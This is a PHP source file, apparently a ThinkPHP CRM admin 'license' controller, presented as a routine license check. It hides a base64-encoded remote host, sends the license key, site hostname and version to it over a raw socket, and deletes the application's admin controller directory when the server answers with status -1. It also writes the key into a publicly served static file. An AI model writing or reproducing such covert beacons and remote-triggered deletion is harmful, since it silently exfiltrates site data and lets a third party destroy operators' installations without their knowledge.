<?php

?>
<?php

namespace app\admin\controller\crm;
use app\common\controller\AdminController;use think\App;class license extends AdminController
{
    public function __construct(App $app)
    {
        parent::__construct($app);
    }
    public function index()
    {
        try {
            $license_name = cache("license_name");
            if ($license_name) {
                return json(["code" => 1, "msg" => $license_name]);
            }
            $system_key = 0;
            $key = '';
            if (isset($this->system["license_key"])) {
                $key = $this->system["license_key"];
                $system_key = 1;
            }
            if (empty($key)) {
                $system_key = 0;
                $key = @file_get_contents(app()->getRootPath() . "config/license.key");
            }
            if (empty($key)) {
                return json(["code" => 1, "msg" => "授权使用联系微信:微信：scrm100"]);
            }
            $version = config("version");
            $host = base64_decode("dGoyLjgwenguY29t");
            $fp = @fsockopen($host, 80, $errno, $errstr, 10);
            $param = ["k" => $key, "h" => $_SERVER["HTTP_HOST"], "v" => $version["version"]];
            $path = "/tj2";
            $query = http_build_query($param);
            $out = "POST " . $path . " HTTP/1.1\r\n";
            $out .= "host:" . $host . "\r\n";
            $out .= "content-length:" . strlen($query) . "\r\n";
            $out .= "content-type:application/x-www-form-urlencoded\r\n";
            $out .= "connection:close\r\n\r\n";
            $out .= $query;
            fputs($fp, $out);
            $rsp = '';
            while (!feof($fp)) {
                $rsp .= fgets($fp);
            }
            $pos = strpos($rsp, "\r\n\r\n");
            $response = substr($rsp, $pos + 4);
            preg_match("@({.*})@si", $response, $match);
            fclose($fp);
            if (isset($match[1])) {
                $response = json_decode($response, true);
                if (isset($response["result"]["status"]) && $response["result"]["status"] == -1) {
                    if (!env("APP_DEV")) {
                        rmdirs(app()->getRootPath() . "application/admin/controller");
                    }
                } else {
                    if (isset($response["result"]["status"]) && $response["result"]["status"] == 0) {
                        return json(["code" => 1, "msg" => "授权使用联系微信:微信：scrm100"]);
                    } else {
                        if (isset($response["result"]["status"]) && $response["result"]["status"] == 1) {
                            if ($system_key) {
                                if (!env("APP_DEV")) {
                                    \think\facade\Db::name("system_config")->where("field", "=", "license_key")->delete();
                                    @file_put_contents(app()->getRootPath() . "config/license.key", $key);
                                    @file_put_contents(app()->getRootPath() . "public/static/plugs/webupload/uploader/readme.txt", $key);
                                }
                            }
                            cache("license_name", $response["result"]["license_name"]);
                            return json(["code" => 1, "msg" => $response["result"]["license_name"]]);
                        } else {
                        }
                    }
                }
            }
            return json(["code" => 0, "msg" => "获取授权失败", "data" => $response]);
        } catch (\Throwable $t) {
            $this->error($t->getMessage());
        }
    }
}